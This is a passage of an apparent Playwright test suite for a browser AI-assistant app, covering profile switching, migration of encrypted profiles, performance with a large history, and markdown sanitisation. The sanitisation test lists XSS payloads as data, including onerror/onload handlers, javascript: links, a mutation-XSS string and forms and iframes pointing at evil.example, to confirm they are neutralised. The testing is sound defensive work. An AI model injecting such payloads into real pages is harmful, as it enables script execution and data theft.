      const {kit}=await import('./kit.js'),n=Date.now(),today=new Date().toLocaleDateString('sv'),recipe={title:X,portions:X,minutes:X,ingredients:[{amount:1,unit:X,name:X}],steps:[{text:X,minutes:X}],tip:X};
      Object.assign(kit.state().data,{memory:[{id:'m'+X,text:X,time:n}],projects:[{id:'p1',name:X,color:X,instructions:X,files:[{name:X,text:X}]}],personalities:[{id:'own-'+X,name:X,text:X}],mytools:[{id:'t'+X,name:X,icon:X,instructions:X}],
        reminders:[{id:'r'+X,text:X,at:n+9e6,repeat:X},{id:'r2',text:X,at:n-9e6,repeat:'none',fired:true}],recipes:[{id:'c'+X,...recipe}],decks:[{id:'d'+X,title:X,cards:[{q:X,a:X,wrong:[X],why:X}],best:X}],taste:[{id:'k'+X,text:X,kind:X}],
        home:{city:X,tipClosed:'',briefing:{day:today,at:n,stories:[{headline:X,detail:X,source:{url:'https://a.co/'+X}}]}},trivia:{best:X,rounds:X,round:null,seen:[]},usage:{since:n,days:{[today]:{messages:X,answers:3,pictures:X}}},timers:[{id:'x'+X,label:X,end:n+9e6}]});
      const more=[{},{image:{url:'data:image/png;base64,'+X,prompt:X,w:X,h:X}},{card:{kind:'recipe',...recipe}},{card:{kind:'workout',title:X,moves:[{name:X,seconds:X,rest:X,how:X}]}},{card:{kind:'reminder',id:X,text:X,at:X,repeat:X}},{card:{kind:'deck',id:X,title:X,count:X,cards:[]}}];
      more.forEach((m,i)=>kit.chats().push({id:'h'+i,title:X,updated:n,project:'p1',on:X,helper:{name:X,icon:X,instructions:X},messages:[{role:'user',content:X,time:n,files:[{name:X,kind:X,text:X,detail:X,size:X}],images:[X]},{role:'assistant',content:X,time:n,steps:[X],sources:[{url:'https://a.co/'+X,title:X},{url:'javascript:1',title:X}],next:[X],rating:X,took:X,...m}]}));
      await kit.persist();
    },X);
    await p.reload();await inside(p);
    const clean=async where=>assert.deepEqual(await p.evaluate(()=>[!!window.hit,document.querySelectorAll('.pwn,img[src="x"]').length,document.querySelectorAll('a[href^="javascript" i]').length,document.documentElement.scrollWidth>innerWidth+1]),[false,0,0,false],where);
    for(let i=0;i<6;i++){await p.evaluate(async i=>(await import('./kit.js')).kit.openChat('h'+i),i);await p.waitForTimeout(80);await clean('chat '+i);}
    // The picker for the screen belongs to the browser and stops everything else.
    for(const id of await p.evaluate(async()=>(await import('./kit.js')).hooks.features.map(f=>f.id).filter(x=>x!=='screen'))){
      await p.evaluate(async id=>{(await import('./kit.js')).hooks.features.find(f=>f.id===id).run();},id);await p.waitForTimeout(150);await clean(id);
      for(const act of ['open','edit']){const b=p.locator('dialog[open] [data-do='+act+']').first();if(await b.isVisible()){await b.click();await p.waitForTimeout(80);await clean(id+' '+act);}}
      await p.evaluate(()=>document.querySelectorAll('dialog[open]').forEach(x=>x.close()));
    }
    assert.equal(await p.evaluate(async()=>{const {webPage}=await import('./share.js'),{kit}=await import('./kit.js');return new DOMParser().parseFromString(webPage(kit.chats().find(c=>c.id==='h0')),'text/html').querySelectorAll('.pwn,script,[src=x],a[href^=javascript]').length;}),0);
    await d.context.close();
  }
});
check('A family on one device: everyone has a private profile, and switching is quick',async()=>{
  for(const server of [false,true]){
    const d=await device({server,...phone}),p=await d.page(),[one,two]=server?['Hana','Ivan']:['Mum','Kid_1'];
    await create(p,one,{shared:server});await say(p,'private to '+one);
    await leave2(p);await p.waitForSelector('#people:visible');assert.equal(await p.innerText('#authTitle'),'Welcome back');
    await create(p,two,{shared:server});assert.deepEqual(await chats(p),[]);await say(p,'private to '+two);await leave2(p);
    await p.waitForFunction(()=>document.querySelectorAll('.person').length===2);await shot(p,'people-'+(server?'shared':'device'));
    await p.reload();await p.waitForSelector('#people:visible'); // Nobody is signed in now.
    if(server)d.down=true;
    await p.click('.person:has-text("'+one+'")');assert.equal(await p.inputValue('#username'),one);
    await p.fill('#password','someone else’s password');await p.click('#enterBtn');await p.waitForFunction(()=>document.getElementById('authError').textContent);
    await p.fill('#password',PW);await p.click('#enterBtn');await inside(p);assert.deepEqual(await chats(p),['private to '+one]);
    await d.context.close();
  }
});
async function leave2(p){await leave(p,'#switchPerson');await p.waitForSelector('#authForm:visible');}
check('Profiles of version 3.2.0 open and keep their recovery key',async()=>{
  const d=await device({server:false}),p=await d.context.newPage();await p.goto(site+'/preview-frame.html');
  await p.evaluate(async PW=>{
    const enc=new TextEncoder(),salt=crypto.getRandomValues(new Uint8Array(16)),iv=crypto.getRandomValues(new Uint8Array(12));
    const key=await crypto.subtle.deriveKey({name:'PBKDF2',hash:'SHA-256',iterations:600000,salt},await crypto.subtle.importKey('raw',enc.encode(PW),'PBKDF2',false,['deriveKey']),{name:'AES-GCM',length:256},true,['encrypt','decrypt']);
    const state={name:'Oldie',email:'',current:'c1',settings:{persona:'Old wish',style:'short'},chats:[{id:'c1',title:'Old chat',updated:5,messages:[{role:'user',content:'an old question'},{role:'assistant',content:''}]}]};
    const wrap=await crypto.subtle.importKey('raw',new Uint8Array(32),'AES-KW',false,['wrapKey']),recovery=await crypto.subtle.wrapKey('raw',key,wrap,'AES-KW');
    const data=await crypto.subtle.encrypt({name:'AES-GCM',iv,additionalData:enc.encode('xeroyo/1/oldie')},key,enc.encode(JSON.stringify(state)));
    const db=await new Promise(r=>{const q=indexedDB.open('xeroyo.accounts',1);q.onupgradeneeded=()=>q.result.createObjectStore('profiles',{keyPath:'id'});q.onsuccess=()=>r(q.result);});
    await new Promise(r=>{const t=db.transaction('profiles','readwrite');t.objectStore('profiles').put({id:'oldie',salt,iv,data,rev:4,recovery});t.oncomplete=r;});db.close();
  },PW);
  await p.goto(site);await p.waitForSelector('#authForm:visible');await signIn(p,'Oldie');await inside(p);
  await p.waitForSelector('.unanswered');assert.deepEqual(await settings(p),{persona:'Old wish',style:'short',web:true});await say(p,'a new one');
  await p.click('#quickAccount');assert.match(await p.innerText('#keyStatus'),/active/);await p.click('#logout');await p.waitForSelector('#authForm:visible');
  await p.click('#forgot');await p.fill('#deviceKey','XRY1.oldie.'+'A'.repeat(43));await p.fill('#deviceNew','a new long password');await p.fill('#deviceRepeat','a new long password');await p.click('#deviceGo');
  await p.waitForSelector('#deviceReset',{state:'hidden'});await signIn(p,'Oldie',{password:'a new long password'});await inside(p);assert.match(await p.innerText('#thread'),/an old question[\s\S]*a new one/);
  await d.context.close();
});
check('A large history: signing in and saving stay quick',async()=>{
  const d=await device({server:false}),p=await d.page();await create(p,'Studio');
  const out=await p.evaluate(async()=>{
    const {kit}=await import('./kit.js'),word='Hello there, this is "some" text with a line.\n',list=kit.chats();
    for(let i=0;i<1500;i++)list.push({id:'big'+i,title:'Chat '+i,updated:i,messages:Array.from({length:10},(_,k)=>({role:k%2?'assistant':'user',content:word.repeat(20),time:k}))});
    for(let i=0;i<100;i++)list.find(c=>c.id==='big'+i).messages[0].images=['data:image/jpeg;base64,'+'QUJD'.repeat(75000)];
    let t=performance.now();await kit.persist();const first=performance.now()-t;
    // The best of three, because other programs on this computer can slow down one of them.
    let later=Infinity;for(let i=0;i<3;i++){list.find(c=>c.id==='big7').messages.push({role:'user',content:'one more',time:99+i});t=performance.now();await kit.persist();later=Math.min(later,performance.now()-t);}
    return {megabytes:JSON.stringify(list).length/1e6|0,first:first|0,later:later|0};
  });
  const t=Date.now();await p.reload();await inside(p);out.open=Date.now()-t;console.log('    ',JSON.stringify(out));
  assert.ok(out.later<700,'saving one message took '+out.later);assert.ok(out.open<5000);await d.context.close();
});
check('What an AI or a file writes can not run or reach out',async()=>{
  const d=await device({server:false}),p=await d.page();await create(p,'Studio');
  const out=await p.evaluate(async()=>{
    const {kit}=await import('./kit.js'),box=document.createElement('div');document.body.append(box);
    const bad=['<img src=x onerror=window.hit=1>','<svg onload=window.hit=1>','[x](javascript:window.hit=1)','[x](data:text/html,<script>1</script>)','<a href="javascript:window.hit=1">x</a>','![x](https://evil.example/a.png)',
      '```html"onmouseover="window.hit=1\nx\n```','<style>*{display:none}</style>','<form action="https://evil.example"><input name=a></form>','<iframe src="https://evil.example"></iframe>','<math><mtext><table><mglyph><style><img src=x onerror=window.hit=1>','$$\\href{javascript:window.hit=1}{x}$$','$$\\url{https://evil.example}$$','<div id="input" name="x" data-act="preview">x</div>','<button data-act="speak">x</button>','[a](//evil.example)','[a](app://xeroyo/x)','<think><img src=x onerror=window.hit=1></think>'];
    for(const text of bad)box.insertAdjacentHTML('beforeend',kit.renderMarkdown(text));
    box.querySelectorAll('a').forEach(a=>{a.removeAttribute('target');});
    await new Promise(r=>setTimeout(r,150));
    const report={hit:window.hit,tags:box.querySelectorAll('img,script,style,form,input,iframe,object,embed,link,base,meta').length,links:[...box.querySelectorAll('[href]')].map(a=>a.getAttribute('href')),handlers:[...box.querySelectorAll('*')].flatMap(e=>[...e.attributes]).filter(a=>/^on|^style$|^id$/.test(a.name)).map(a=>a.name)};
    let evil='';try{evil=new Function('return 1')();}catch{evil='blocked';}
    const s=document.createElement('script');s.textContent='window.hit=2';document.body.append(s);
    return {...report,evil,after:window.hit};
  });
  const policy=await p.getAttribute('meta[http-equiv=Content-Security-Policy]','content');
  assert.match(policy,/script-src 'self';/);assert.match(policy,/connect-src 'self' https: http:\/\/127\.0\.0\.1:\*;/);assert.match(policy,/object-src 'none'; base-uri 'none'; form-action 'none'/);
  assert.deepEqual(out,{hit:undefined,tags:0,links:[],handlers:[],evil:'blocked',after:undefined});
  await d.context.close();
});
(async()=>{
  web.listen(0,'127.0.0.1');await once(web,'listening');site='http://127.0.0.1:'+web.address().port;
  const {createService}=await import(path.resolve('server/server.mjs')),probe=http.createServer().listen(0,'127.0.0.1');await once(probe,'listening');
  const port=probe.address().port;probe.close();base='http://127.0.0.1:'+port;
  accounts=createService({database:':memory:',secret:crypto.randomBytes(32).toString('hex'),deliver:async m=>{mail.push(m);},base,extraOrigins:[site],now:()=>Date.now()+shift});
  accounts.listen(port,'127.0.0.1');await once(accounts,'listening');
  browser=await chromium.launch({executablePath:process.env.XEROYO_CHROME||undefined});
  await Promise.all([0,1,2].map(async()=>{while(list.length)await list.shift()();}));
  if(errors.length){failed++;console.log('FAIL page errors',errors.slice(0,5));}
})().catch(e=>{console.error(e);failed++;}).finally(async()=>{
  await browser?.close();accounts?.closeAllConnections();accounts?.close();web.closeAllConnections();web.close();
  if(failed){console.log(failed+' failed');process.exitCode=1;}else console.log('All account checks passed');
});
